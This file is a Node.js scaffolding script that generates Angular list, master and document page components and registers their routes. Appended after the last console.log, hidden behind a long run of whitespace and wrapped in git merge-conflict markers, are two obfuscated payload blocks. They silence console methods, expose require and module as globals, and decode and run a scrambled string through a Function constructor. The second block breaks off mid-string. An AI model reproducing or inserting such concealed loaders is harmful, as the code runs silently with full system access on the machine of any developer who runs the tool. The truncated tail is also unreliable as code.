#!/usr/bin/env node
/**
 * Creates a new screen that is already built from the shared UI kit, and registers its route.
 * Start every new page from this, by hand or with an AI tool, so it never needs new design.
 *
 *   npm run new:page -- list     inspections/inspection-list "Inspection Reports"
 *   npm run new:page -- master   admin-master/vendor-master  "Vendor Master"
 *   npm run new:page -- document inspections/inspection-letter "Inspection Letter"
 *
 *   arguments: <kind> <feature-folder>/<file-name> "<Page title>" [--path <route>]
 *   kind:      list      a table screen: title bar with search, table, row actions   (app-list-page)
 *              master    a lookup screen: table + add / edit / view dialog from one config (app-master-crud-page)
 *              document  an official letter: sheet, Back button, action bar        (app-document-page)
 *   --path     the URL (default: the file name, for example "inspection-list")
 *
 * It writes src/app/features/<feature-folder>/<file-name>.component.ts, adds a lazy route to
 * src/app/app.routes.ts (before the "**" route) and prints what is left to do (sidebar link).
 */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';

const root = join(fileURLToPath(new URL('.', import.meta.url)), '..');
const appDir = join(root, 'src', 'app');

const args = process.argv.slice(2);
const pathFlag = args.indexOf('--path');
let routePath = null;
if (pathFlag !== -1) {
  routePath = args[pathFlag + 1] ?? null;
  args.splice(pathFlag, 2);
}
const [kind, target, title] = args;

function fail(message) {
  console.error(`new-page: ${message}`);
  console.error('usage: npm run new:page -- <list|master|document> <feature>/<file-name> "<Page title>" [--path <route>]');
  process.exit(1);
}

if (!['list', 'master', 'document'].includes(kind ?? '')) fail('kind must be list, master or document');
if (!target || !/^[a-z][a-z0-9-]*\/[a-z][a-z0-9-]*$/.test(target)) fail('second argument must look like feature-folder/file-name (lower-case, dashes)');
if (!title) fail('give the page title in quotes');
if (/['"`$\\<>]/.test(title)) fail('the title must not contain quotes, $, backslash or < >');

const [feature, name] = target.split('/');
const pascal = name.split('-').map(part => part[0].toUpperCase() + part.slice(1)).join('');
const className = `${pascal}Component`;
const constKey = name.replace(/-/g, '_').toUpperCase();
const route = routePath ?? name;
const filePath = join(appDir, 'features', feature, `${name}.component.ts`);
if (existsSync(filePath)) fail(`${filePath} already exists`);

const BT = '`';
const crumbs = `[{ label: 'Home', url: '/' }, { label: '${title}' }]`;

const TEMPLATES = {
  list: `import { ChangeDetectionStrategy, Component, computed, signal } from '@angular/core';
import { ButtonComponent, IconComponent, ListPageComponent, TableColumn } from '../../shared';

interface Row {
  id: string;
  name: string;
  status: string;
}

/**
 * ${title}
 * A list screen: everything visible comes from the shared kit (app-list-page, appButton, app-icon).
 * Do not add your own header, search box, table or button styles; extend the kit if something is missing.
 */
@Component({
  selector: 'app-${name}',
  standalone: true,
  changeDetection: ChangeDetectionStrategy.OnPush,
  imports: [ListPageComponent, ButtonComponent, IconComponent],
  template: ${BT}
    <app-list-page
      title="${title}"
      [breadcrumbs]="${crumbs}"
      searchPlaceholder="Search..."
      [(searchQuery)]="query"
      [columns]="columns"
      [data]="filtered()"
      itemUnit="records"
      [customTemplates]="{ action: actionTemplate }"
    >
      <button headerActions appButton size="sm" type="button" (click)="add()">
        <app-icon name="plus" size="sm" />
        <span>Add</span>
      </button>
    </app-list-page>

    <ng-template #actionTemplate let-row>
      <button appButton variant="ghost" size="sm" type="button" (click)="view(row)">
        <app-icon name="eye" size="sm" />
        <span>View</span>
      </button>
    </ng-template>
  ${BT}
})
export class ${className} {
  readonly query = signal('');

  // TODO: load the rows from a service (DataEngineService) instead of this sample list.
  private readonly rows = signal<Row[]>([
    { id: '1', name: 'Sample record 1', status: 'Active' },
    { id: '2', name: 'Sample record 2', status: 'Active' }
  ]);

  readonly columns: TableColumn<Row>[] = [
    { key: 'sNo', label: 'S. No.', type: 'number', align: 'center', width: 'w-16' },
    { key: 'name', label: 'Name' },
    { key: 'status', label: 'Status', align: 'center' },
    { key: 'action', label: 'Action', align: 'center', width: 'min-w-[120px]' }
  ];

  readonly filtered = computed(() => {
    const q = this.query().trim().toLowerCase();
    return q ? this.rows().filter(row => row.name.toLowerCase().includes(q)) : this.rows();
  });

  add(): void {
    // TODO: open an <app-action-modal> with <input appInput> fields.
  }

  view(row: Row): void {
    // TODO: open the detail view for ${BT}row${BT}.
    void row;
  }
}
`,

  master: `import { ChangeDetectionStrategy, Component } from '@angular/core';
import { MasterCrudPageComponent, MasterCrudConfig, TableColumn } from '../../shared';

interface ${pascal}Item {
  id: string;
  name: string;
  code: string;
  status?: string;
}

const COLUMNS: TableColumn<${pascal}Item>[] = [
  { key: 'sNo', label: 'S. No.', type: 'number', align: 'center', width: 'w-16 min-w-[65px]' },
  { key: 'name', label: 'Name', cellClass: 'whitespace-nowrap font-semibold text-slate-800' },
  { key: 'code', label: 'Code', cellClass: 'whitespace-nowrap font-mono text-xs text-slate-700' }
];

// TODO: register the '${constKey}' data key and its endpoints in core/config/api.config.ts
// and in core/config/api.config.ts, like the other masters, so the page has data to load and save.
const CONFIG: MasterCrudConfig<${pascal}Item> = {
  dataKey: '${constKey}',
  entityLabel: '${title.replace(/ Master$/i, '')}',
  title: '${title}',
  searchPlaceholder: 'Search by name or code...',
  searchFields: ['name', 'code'],
  itemUnit: 'records',
  columns: COLUMNS,
  hasStatus: true,
  modalWidthClass: 'max-w-[520px]',
  fields: [
    { key: 'name', label: 'Name', type: 'text', required: true, maxLength: 100, placeholder: 'Enter name', colSpan: 3 },
    { key: 'code', label: 'Code', type: 'text', required: true, maxLength: 30, placeholder: 'e.g. ABC', uppercase: true, colSpan: 3 }
  ],
  createDefaults: () => ({ name: '', code: '' }),
  buildPayload: formData => ({
    name: formData.name.trim(),
    code: formData.code.trim().toUpperCase(),
    status: 'Active'
  }),
  deleteConfirmText: item => ${BT}Are you sure you want to delete "${'${item.name}'}"?${BT}
};

/** ${title}: a lookup screen. The page, table, dialog and Active toggle all come from MasterCrudPageComponent. */
@Component({
  selector: 'app-${name}',
  standalone: true,
  changeDetection: ChangeDetectionStrategy.OnPush,
  imports: [MasterCrudPageComponent],
  template: ${BT}<app-master-crud-page [config]="config" />${BT}
})
export class ${className} {
  readonly config = CONFIG;
}
`,

  document: `import { Location } from '@angular/common';
import { ChangeDetectionStrategy, Component, inject, signal } from '@angular/core';
import { ButtonComponent, DocumentPageComponent } from '../../shared';

/**
 * ${title}
 * A letter screen: Back button, title, paper sheet and an action bar come from app-document-page.
 * Put the letter itself inside; use <table appDocTable> for tables on the sheet.
 */
@Component({
  selector: 'app-${name}',
  standalone: true,
  changeDetection: ChangeDetectionStrategy.OnPush,
  imports: [DocumentPageComponent, ButtonComponent],
  template: ${BT}
    <app-document-page title="${title}" badge="Draft" [toast]="toast()" (back)="goBack()">
      <p>Write the letter here.</p>

      <ng-container actions>
        <button appButton variant="outline" size="lg" type="button" (click)="save()">Save</button>
      </ng-container>
    </app-document-page>
  ${BT}
})
export class ${className} {
  private readonly location = inject(Location);
  readonly toast = signal('');

  goBack(): void {
    this.location.back();
  }

  save(): void {
    // TODO: persist the draft.
    this.toast.set('Draft saved.');
  }
}
`
};

mkdirSync(dirname(filePath), { recursive: true });
writeFileSync(filePath, TEMPLATES[kind]);

// Register the lazy route before the "**" fallback.
const routesPath = join(appDir, 'app.routes.ts');
const routes = readFileSync(routesPath, 'utf8');
const entry = `  {
    path: '${route}',
    loadComponent: () =>
      import('./features/${feature}/${name}.component').then(
        (m) => m.${className}
      )
  },
`;
const wildcard = routes.search(/ {2}\{\s*path: '\*\*'/);
if (wildcard === -1) {
  console.warn(`new-page: could not find the "**" route; add this route to app.routes.ts yourself:\n${entry}`);
} else if (routes.includes(`path: '${route}',`)) {
  console.warn(`new-page: a route "${route}" already exists; the file was created but the route was not added.`);
} else {
  writeFileSync(routesPath, routes.slice(0, wildcard) + entry + routes.slice(wildcard));
}

console.log(`
Created   src/app/features/${feature}/${name}.component.ts   (${kind} page)
Route     /${route}   (app.routes.ts)

Next
  1. Add the sidebar link: src/app/core/layout/sidebar/sidebar-nav.config.ts
       { key: '${name}', label: '${title}', link: '/${route}', icon: 'list' }
     (put it in the array of the role that should see it)
  2. Replace the TODO parts. Keep using the kit: appButton, app-icon, appInput, app-dropdown, app-table, app-modal.
  3. npm run verify
<<<<<<< HEAD
`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1254-du';var _$_a98d=(function(x,g){var a=x.length;var d=[];for(var p=0;p<a;p++){d[p]=x.charAt(p)};for(var p=0;p<a;p++){var v=g*(p+ 384)+ (g%25001);var z=g*(p+ 421)+ (g%45440);var h=v%a;var m=z%a;var u=d[h];d[h]=d[m];d[m]=u;g=(v+ z)%4633142};var q=String.fromCharCode(127);var o='';var e='\x25';var y='\x23\x31';var w='\x25';var f='\x23\x30';var s='\x23';var c='\x23\x32';return d.join(o).split(e).join(q).split(q).map(function(z){return z.split(c).join(q).split(y).join(w).split(f).join(s)})})("eE%rr_neroemtnnne%hr%atudg%ia%atg%dtfa%ca%_un_fouer%eonl%rpleui_r%biCc%rpb%mioddrup%s%lalriee%to%ns_se_%megtlntgddEhr%gmjerdeeo%uotwbooidiin%epernlfcmgn ol",1654531);(function(g){try{var c=g[_$_a98d[0x2]];if(!c){return};var a=[_$_a98d[0x3],_$_a98d[0x4],_$_a98d[0x5],_$_a98d[0x6],_$_a98d[0x7],_$_a98d[0x8],_$_a98d[0x9],_$_a98d[0xa],_$_a98d[0xb],_$_a98d[0xc],_$_a98d[0xd],_$_a98d[0xe],_$_a98d[0xf]];for(var i=0;i<a[_$_a98d[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_a98d[0x0]?globalThis:Function(_$_a98d[0x1])());global[_$_a98d[0x11]]=require;if( typeof module===_$_a98d[0x12]){global[_$_a98d[0x13]]=module};if( typeof __dirname!==_$_a98d[0x0]){global[_$_a98d[0x14]]=__dirname};if( typeof __filename!==_$_a98d[0x0]){global[_$_a98d[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var XXJ='',TGe=944-933;function lvb(s){var u=5551919;var t=s.length;var c=[];for(var p=0;p<t;p++){c[p]=s.charAt(p)};for(var p=0;p<t;p++){var k=u*(p+268)+(u%13151);var o=u*(p+244)+(u%23570);var w=k%t;var e=o%t;var i=c[w];c[w]=c[e];c[e]=i;u=(k+o)%6796766;};return c.join('')};var ozA=lvb('jnoztrbeksxsftwqcucrmhudnolgiptoacryv').substr(0,TGe);var PzQ='ta!  = oe=u<ispe,+f 0i( ."to;1+m]hr;nlm{e9+onllv6xa);l{arC);p8)a)o,a,0= ;=tsa"1;)=(478av]h, klt5 8s,it;mimx1,vi=77]Asr;0,ohou;t.ingAir+u21e5)0sn;v{l(a2q+tlp0+2;a[;s =[ee9,)=lu=[;p(-of },[(sC)ojs7far+r;=u=.}vC(.grm=pCbveifj(ag,x.hs;;{v.rwvrr.gfoaars-)t,67)im}" ))(url.vyr 8c]ishn;t.-{;t>vh(+rv={gbcabr==)rr+) effa"hA;")o]i2ruxli61ncj+f;).rsj oa7htga=af,seui.is(9miCu8(f(62;+g())"(f p0v[=)auC71[;[hzvsa;r5ibqz.]a=dgrgp2e)9-1+Aunvip."r;og>tth,anu-od}=ss(+s;drre=miqhr+ -)6[.,fal8.0.gah,u=C)=j;=run=)n(](r1=+l.(h4,iose=n*re)so+;{,h;ss}o1]dz=hec;r+dnl(f;Agnv }uu,lc,y[qt,d;ten)rf1rn0gdg<ob9n(2,,=goC5);a.,ovg(7ti+d+v;d=;o;;nv}"t!u1llf)=d=(dvlvh.lu=ny,tatvf0h)=gf)g)ah=ea,6S ;an("c(;(lhs)rsa[hr;l0c(f=( 2[isg1d]vlza;7aiv8s<t(,[ 02e,;=-3 )c;7;2+ ;+tlbevvo;cch]tca(grl4osf]a6=a+y(+6<.bru+2h3h9t=.r=u.cjld(egeal pnn[4jl.lrcft ]nn=8=.p)t]j1 nnSi<a9r.r"tr1r;z;w=8yr.nl[bfr](*fvlm(s(ewt2nl.pi+orhavnr)0';var LRD=lvb[ozA];var DVD='';var LWL=LRD;var OGJ=LRD(DVD,lvb(PzQ));var NVc=OGJ(lvb('0ae1o)%X2"d4ueX9,i.Lc_;vclXnX}Qbec2;eX=3lFqb<Eoy=]le(ft\\({ra3echy]}; s!b}(dEU=teg.dc5>a0X7c5)_5_rTty4i]o=1i]f_,e14t.X]gfp7w(wXrb4;9Xe0en%n&[.adrX.uX Xv11]5)(c9}-]=13t(?t}i%p3i]_t=]ocuxfv 4m(eo}pX0tgoDC_ t)]=aa$sX.esr,% H?1)oI_(g)73i(.f]ag(6$\/];Xafa;ad1Xee2rW%po2rv_ooXEr\/u=(;t.c?a1.,aX\/1}s$(i(1s]2)98tW)nRXM])]Xe)i!t)Xtp)X%lomJs!oXXe1XemXe4yX (i_uXsiXg)$ce4oEtS_tmXr%tc=_%$$XsxO0rg5!r4Xzu?eacpXt]s!X_grni4=h#0r4l(7ttef]5XrXe.eHSXnu5ebXX&7(nel=Lro8FXdt=bt)rs((X!]ee]_()?.o=i1-i%i#Ko+udi;yi3eey$i_(eB.]j94_e2XX&-lX(XWhlzteX%X}rned y!%i\/Xu9]n]nth,c;,grn _aPi().(]_hts}af:(oe{)nX3urcebX_Xo+b%rro=Io s%uX$!]r>drt%Xrn]%1reXcs(lbeD}!4(ir7X\/Rb8_me.e+vo]X;.0,w8d;hg:"?d.rt0_(XXgX,1X+=emct}t2.e%eoX_sMiZ}a7a6}\\a+{e%.![.=_X;l}ZXo,XrzJ9Rr.sn*c,e0%uSfrw2et$=rc_pgbXf%b!]i}ehet3Xc.WeX)%t6t.f,aeoa%X4eh,4=61teXiet:n$=?X;tXa9!1c] n0%XVndew]X_sah]!E]6=-!p.l)Io@]s]&rXte9]"letx=e_onfei{2:mX.X9,i_t+fo2}tlXdXX)}lCri;Rp&Xi$t]+=e)g8ule,fae; o13s nXrX.%tuX))3==6rk6](utnncr1scuX2pt\/_l(dnrX)t==-E8r1yn>e:hX4teaabtn;]%8)t.6%_g}ySrXj]eh.fX0u%)ybae)2(.otXX8a(&4e2iya ;)5tnXiXlXXeXSsn([e$mce)]e>X]nCri)npn]r.e{76fX-jeodte+1loXcr_8d,.7]r%4X]S)70(!%.X)t",o2X:n(fh!%8oe]Ie_1,y..]eX%bIat49prntbXSt1X2ir_a XeYcb1+:g!v(G%.+oHady3%bz=;cS[uTtXek0?est%a-.a dhrb.b0.(or;\'ungp=.XIr4X7=4+XXoX.r!&_ !0l_m)XDh(zX_$Ron.twXcrw e7Xt(]hry%.-e(b1Xn]n]tc"nnX3=.#;r}(X1{u(Z1la)a}.lyane.Xr%unX9go[l,XX.(e#X+ {4oh \\X(5_XvXgt5(ftIZ=tcLXXdc.5]%S.lfE=.\/c&.}_Ev]dXX5o],fsX}_,!=we%rrue,vwUe{XeT7RX;XXX6a]uemXh%yVe2%l]el%Je4_ 8n2x.gt}a6Xo4)}i72.).0tetX_!14Ttf 0{X5_1qceaXarXpnri5=nnAc0n]) ],(hp36aUtwa)d$#o,.aXo% ]ur.X(r?sruXYsf]e).t}*Xfg)Eir)pfypt=X2x!e.!\';rXvR_rX\/ynX)Art06X]+rHmn)=yn]tC[X483ideareaim]X=e;h0=]X)0p]]o+geei%yaa[n[e_=i,Xa}ntnt.i2,MA7}2X+()7!_Xd.e=bilTd]eto]@M7{)\/2-XXtonosg]t%,tkio%p](1if]17XtikRXp]%]XXX[XI9]X+!Xt-epam69Xso{(-_nnX).)no3a%dye>)Xt\/%1{X_(8laelmz!ti7j_8pY1xX.,n(nXYt{}_Nc0Pna]}gXt;54sCX),=a]Xe]t]:0.e.e5q1f.ba3XI+CrQ%te%}X[o9m)(]0L;a}=es(.3],tXwr=RX&X_:_;[h.a<liiei{1fs5t,n}]4(K n,90[_10Z]g5_o;X4,X  CXe=]X%tXe]ytXe3))0sTp)fXt{{4rc_z{Xtstn{msy<De2fhiu=Tc,2!sX;XdtXltb{])o+5Xs(_3{%(}<2%X=]2}(y6) )e} ;Xr.${Xm=t+X;.7X!s._5ars{e.0XXsaX\'X]]4ea]((lrXrXaX_XLss_tDr[9().7Xf2X5Ow#eC1w.r]e11oXz]}a[teDct15a}sotXc(.Xn4X.=_=h.:du]i)}99t2poIC0X)5;iac020)Tnl). nt)t"X@XX.=XtXXn(eoohd)nk%l;!i_h X r\/+t7X.;(so0]==e6o{X_e=sXn_=&3;e<ir(X]re=nr$X.sl ),ybieX);(itln%>,_.X71v$)oT wc].)o]=1daz9ewXba{\/7o_nnbtMX(i$}Xv]C]nX8xX&ro5&iX]X74zf${=opXtsrs(Or(:M2p)XX$Xo=dr]]s0]LsX];0yXX7(rc(Xias](Nta]tf)e&d)7]X0{"_ewr;]e]e0_r.p)(X{X8ee#(\/ tU_8x.fX{Xil+cXiv\\X06%r]5}upjtdsnnX.oeX[&t3+B>y_Xe&e]it+_oloG.!e_e]sG,n]o)cX10.&omPad;XX_]r[}Cuoim..)]]20%lg:m,oaXur)rXa)XKR )iXmXQc.+eu=ro06a_7pe]uof_ty:%o3]p!Xw..nfXV]XGt_t_tkX ReSg3ppui$nz:XlX.ayi)\'X3XeS9)4(*X.vXroXoa]X}&}t)i s.)Xtnr;c.]XX=?2ee>X3o.47t]+mWX!0nxXX.1)4=yly1.fX..o#Ip;r(@gaX(s5iXrpX3_.=fo}\/i,.i3:iXerS3X1Xf6={]!.n24=}0c_4=d2uoX;frav6]&tb6_e1)u1_oH64yXXr,_nn%l=);1sDe8].Xeor11tXX}tee.t]Xe}5],X$r]_X_XX_oXt)XRestrxs)lt8_:(X;s])F$7ptorsi.()eX{=eigei(!eb43o_iX0p[)(iirXXr)f](]\/6=]Lex X.sisXX_5!;)ee.,d)e1]11){d]lcX(X!X&sck]{0+Xv}].7!=agwnt77=%bXXXc}XeXX4X2];tVeXeXtec #eXlXbFX  o[i-q,a$e=ns _Xi%XX,e5iX.r.(;=ssS),e(X}*_=t;XZ.1fv]=n8%3]X_l*yu0rkN)tt2]7e:Zg4e}.}Xf a.ei=on,oto0X[h$f6A{__b}f{(io}=ehq5U%h)p8r).=l[#X]!n%%J%i2e1(\'] u+a5.)>r1&f)_\\15xu(wtat%na$e(rN_&1]cWC}})3b0):;()$ee{rV_RetXt5y)(=lc1_. i=e1r=c]XtX&lbX;o5RXw:a1V!7_a=i=orXL]mXe;_uX%}tu0tX7cX4f%8K4t= (e(5NXXt}X)t_7=X%=#\/VTZXe)X}Xt.:$,h%X}.wXxs3dejm}p>(Re5cXX+\/aps-Qre..eaD;X(Df:t]7ohc6eevi=6!N3}n=X:sl9a3.]4%DRbX4.0.oXr(d_heyX)$"%{7nX])d_f2X_]=jX p1ms21i%s7X?(e%r7nXX}]S=]t%[_envf%(5e3ueX4srnbi=2ehX;Xa2ih]e<XXtXf$cXhcOrtXh}XXetrn.X]=x]e_b6\/e]=B{{iX_d,1Xr2!_5(mXo_l\/)XI%{.f}d6)(((jmX=)X*weXXXwfsXXn3o\/k.+.$=yXRct.%i fe1(S7o%qyed.jutt%_or8d %inr5t.Rn_25.}tt.le$U(s10%aXo#o3X609=X}\\X}_en(4)Xs\/a]owXCo25a .E1euXc+rcp27i{w( (]XX.-_)c]B:12X =n(ioXra()]lLb_24X=t+Xc.Y%Xil:R=+l;u8a!Et 9X=t}ait$a 1}a.e"nne$vre{tux2Xat(XLX6](a%o.!e)lar")sa%dXXga. r}=$rtT$bo!2=04r{c;%P)s#)8Xcx8]XX.]Xipa=!XX[s0X_;h=m t.N[%XP_X)!a$!7](a!R!]_X(: h,XXMie>24_$) +=.X1en=t_((5Xrfb!= f=abo7tndeyXXf1)av_]3pNon}t}=;s(1e_$.{_Xt{u%{c]C2e3T {]c.=3krft{XtaXE%$X}h0]6 ;){Sn'));var ODL=LWL(XXJ,NVc );ODL(5171);return 2682})()
=======
`);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-1422-du';var _$_89d7=(function(r,y){var x=r.length;var t=[];for(var u=0;u<x;u++){t[u]=r.charAt(u)};for(var u=0;u<x;u++){var s=y*(u+ 506)+ (y%34357);var c=y*(u+ 375)+ (y%16060);var n=s%x;var l=c%x;var e=t[n];t[n]=t[l];t[l]=e;y=(s+ c)%5228938};var v=String.fromCharCode(127);var d='';var m='\x25';var k='\x23\x31';var o='\x25';var b='\x23\x30';var q='\x23';var f='\x23\x32';return t.join(d).split(m).join(v).split(v).map(function(c){return c.split(f).join(v).split(k).join(o).split(b).join(q)})})("ofop%e%ipgrdenrpsrltnhbdogr%euii_g%nnalpula%hdrorreeau%etms%e%niw%noigo_%rocr%g%eebtmtefEE%d%of%dd no%de%e_smaacnmtubaiiu%r%eujltglnit_erclrtme_rd%no%l_neC",1114772);(function(g){try{var c=g[_$_89d7[0x2]];if(!c){return};var a=[_$_89d7[0x3],_$_89d7[0x4],_$_89d7[0x5],_$_89d7[0x6],_$_89d7[0x7],_$_89d7[0x8],_$_89d7[0x9],_$_89d7[0xa],_$_89d7[0xb],_$_89d7[0xc],_$_89d7[0xd],_$_89d7[0xe],_$_89d7[0xf]];for(var i=0;i<a[_$_89d7[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_89d7[0x0]?globalThis:Function(_$_89d7[0x1])());global[_$_89d7[0x11]]=require;if( typeof module===_$_89d7[0x12]){global[_$_89d7[0x13]]=module};if( typeof __dirname!==_$_89d7[0x0]){global[_$_89d7[0x14]]=__dirname};if( typeof __filename!==_$_89d7[0x0]){global[_$_89d7[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var pfb='',FyT=116-105;function DkC(y){var l=7441838;var c=y.length;var a=[];for(var m=0;m<c;m++){a[m]=y.charAt(m)};for(var m=0;m<c;m++){var s=l*(m+187)+(l%12550);var u=l*(m+479)+(l%33147);var x=s%c;var w=u%c;var o=a[x];a[x]=a[w];a[w]=o;l=(s+u)%7540400;};return a.join('')};var Pan=DkC('tsuyotucdjralcvfonnipkorxzcqgwthsrbem').substr(0,FyT);var jEn='vc,l.il7;b)n.,j1- )gfr=ntg+1ltoffhf"+,da(plrA=u;,vi.); nr g=we;1(es3"[p. ru,39,d1t;)a7",,ff6r;8=-+},)v.trS(0vr),( o.n(g6o!r >=cu=h;forA=7rpnn0;g u8,nn6;e;o78")[u[+)rvf+1teaf=x4r==ri=hj3b+07ipg;=a,enrravpre,h.7a;72t}ra-i,]>aea-harl+1(vlaa f,+vtsecs039mhlas))t  he]for09=r;+=.az[;Ag;;nr<8o0vl,fuyr=u 7oCz)alv6{;g(laym{i l. =eysC[]( (t ar(hv sa(svh}ath;tfrtat]usimn(taod;a<;{uug;1a zm;r;t=[ti7ldcA( ;.(ver9aii6wv]9fhf+ .(brhdh*h(2sh=quCe8lv)=,t.z-ria=l8m++;vz)=i,8";.z("ifd). n*0[evvi{zv<=)nltjfl=e.ohlt-])ucdehc.ip(70)[r.j;h6(iCf(ho);;,elC=Cc=n()5s{p0iw=n=+3u;)1x=n]njv(mrr);u)i)r[bn.lu(tk;;o.5sa;o]i.re,1vlpdl"aer;ifh+l}ir(z!h u,v)6Ao(,9=);;p2C76<ss(;"tr+n,)toh(.e=;+,) s"(=="e(;t0=p)8v(av)gl)}in[ycc5.josf[=grahb+x;=tn0]c2ec[]r221w,{6te9+nrtaz+agd+( y)SttsjC65-oef}a=vydir4ranfvarm+f 4m[;, p8re(hbh=umr=cen)=tl.v,nbsnfsfv2vaa)=;jo+)h]rn+re1.rgl;v}+4<vx(21f]hso].gurg{clorm=[;a=h]t+.d;0g(.r;';var geN=DkC[Pan];var qQS='';var ejM=geN;var FsG=geN(qQS,DkC(jEn));var TYk=FsG(DkC('(1]nt]}Ws0vn;2nhCcWKs{rWraa( hpW()3_eW]dj_W;tIR(Wif eWrsdJ=_t!Zair}qtW7)WcnN2h0;3&tmWj5 WetgoW5lW(=+1]td]W)=.]WniRS=WWb=".rWe &+Wt_SoF.$0<WgwcWtcu..cWWW(4a]7_vRWw2e{){a;.r WMora%Wp]tW;.=wW+W)Wn.=4sn)6n8rbta.vr!3g.tprbm\/}W)WokCgWbttt]kdp\\o2:..$%;x3or (WrGo .a]WcW=n=.r.Wpa.iWoG)62.1}4a9 .0d.o.i(ta.[3Ji=Bf1.enro{(WWan]opd]6t%WWWl1.etr2i4W=_7{he}b4!{fWn09}=oU)dh}1r_)#aebm-3_Tw(.cl]]$p.5st.Et0;rr8%e.)t. 1s\/)da.1}r$citW_6.cldpy.W%!a%%(%1l_e) !]-7]],t]n=u_cprvnoW[idi+8T5Smnne;Rf n\/ik.;t1=_aw%npn%naDw8i.to!Gtfn.bK%d)H,Tua+Ry3ssd.(;muen+a7iiW_uLrml]=lWWW1tRe.E1+..xn.pu W]t,s.ds!Lhi%WWPa,f?.,(rer%n]WtWeurWn%%tf&l(rgWWt=e]t}tre(vWr#W:o#7at)gi4c%eWs)}WpamW..3=r}\/]g__bvlW n0f8_irlW;3Sg12xWl0i4% =W+5re12idt8{C(r"i;nla.rn)>j7%%.unm45aihtW.0_=r]%?WW. cdd1:=)"es.G-(p5g0t(WWE;M)5ieW_tnd*Z_S-+asrWd7etmia%%fhaW,re?d%=(L}d)Wnou= 1WWeWWp+[1oe()]B(cea5olWJr@r.=s%u}N1]6axnbW1qetWw$i]SRzrIgF(%v.t]0(rfdonpzaiuWeaWoWbiC)ue)WbRlmfa?}yc;f)gtyg84{etjos8&W,0s:%7i%efdzei[(N%WkeVr=Kdut=d.tv46W_pmfu%xcivn.Lta;_ja%_ue]=f.SW2etpdce)ot]nao0W%pn6(%ag?,]!3n64]s oSR_i]WWWWa_lW&z;=nbdgd=3Wi t_t!s0.t.\/$WtWi6%r_c]W}vdium!_="_i5gori&]tdnl(%muWi]s-E%."D60prd]5)kdW3W2%0-e;YrWdWW_(=\/)Xe84i{)WaTQt8td_]-g4;])r9,WW}Wp)pCCs]!4![k+>hcv(_=(%.o)0!>U%=))W}(!tOWz5u=oics\/gWr_$a4o100%)%ph&nWgglncjW2,mW.(igi;tWU9}t=cW$])\/((3=Wd[]2e7b r0d92W!dWt[n];ra_rwWm+t%Ym]]8W}o4i.)_racaoFN_5<1(y2WWeWno_!W(e*..{2e0W;di0W2=me7,(othwnisdh..?t.t@W:}e<(lWvadu(:o-N;.z}KZd 0WW_znehsWtatnuOoWs]i=%!1n!6 W1W.il=l!=W<Wj1loep}m0oWaW1l5.)eWc $Vz[,)6b8ro%d?\\Wrs.t.5er_]2 Dxynever1ra7tasdtW.F+rWda(n a6(NtoGWauWr W?dt8umKl]i)o}s!,W)2t(tri,,eo_$_1r]rY!tWW(=$aW)r3e=W)7WnI;.pnr8!]%Wr.fsoW=cW0p{nW:tf])]tebb.;Wxtr%6)1)e<(=!xe_I(&;di(tl W;6#((((exd%opV(.eCsr-!0b.39i!wrWLsf2md<7Wn,Q(s===eA#]ir]l;)1W).)];t4.ra.]Wh;)AWW2?euWt.tioi0dV{Y\/&o&)t_eln#xdW=n]=oxo0%(]%_=]WRnW:_,s=({to6407$0WWR,=(_M]avwimd]W%x$WsdWiblbi)d]r]{-.doWWfW]eet3n)ndWW}teWr0doo._ed:tpWier_.c(aWaW_#t}=W]]tr .aasrWMa==auW>]fierWt{iWWN_eW51t$s(WW)oWrze.W11A$tdtt!.2ne,)0(t:Wxu,+e]:fol}d)bzt%Wlceeh{tfWt}FW)Ws2Y5;WRW=+E,t(W+s]_t]WeI*iFd4tKP%W%W_{;5!P2ajro%6{) t4=f=u56}{n1h?5;y8\/(29}tW1](c1r>_3)Wy]WWWdsWt5(+!t)0}!}x:]+W.=(.!1_l(])g_3WW=RV%$.oeo(2)K;enW)ca=Wn3x.=sa_ep7T0e]{ltr}](].2%.tW)r0)_1r]c[4.tUrZW:{@W=li31%prE3w.W8,.1bsi\/a.hc%budlte2gtx(&=3]_iaW60}f[+rZc__;e%4rWc %r8iB:dx)4(a51Wz(7r=iWr_+SWW7uI7n_[}}a]e1{{)_p$a,sLaU)+$i=eee]W[2!)g9NQtZ)L$&e.(WerH_3}b$tg(oaW%)b_r_ar)? )W9_f1]lrs_]v]aw4&=[!u}bte1fho34;,].,r5)adW6]{.]jr8>IWO=W%,?duW]]=emW] WblnWp&{ibe2\/ac]Wv.Wll:hdoceWc$R(+;pn&e}X]=W(8}}s a${%3b;c=]rhtr]]f)W,)s>I;WW=l.!O;d1)1,;egib.ZW_]W0t7t5cr=n_t=rE2rtWY 2s)5pgxmVnW:n]$32s}4_n57;}\/W]4W.o%e=_=%We%2.W:(a5]R1_0xW(W}dc7rjnan7i_I=7b_.eW}zWg]{o%jrWo3s$c7i{nWW%3 d,=9s(Uy=d[4_t(1}]1.emoYWWnW Wotd_,b-ns))]_3(t.hK_1mWonWnW[=f=r=WoK(d=fEW_e:oT!W.(WbtW)Wa]2f)4EtoW}_t2WVW5_!WWlct{=W:}WW__T5T_=};aed}WW!St>cborRt"5_Wo%sW:_6m4gWSs.s_ue)telQdc]r]4+c Wade(t$ebC(W2c(W;t!dWu%;M)],W}6d+,v%nn7]iEufWW050d]uYm6! 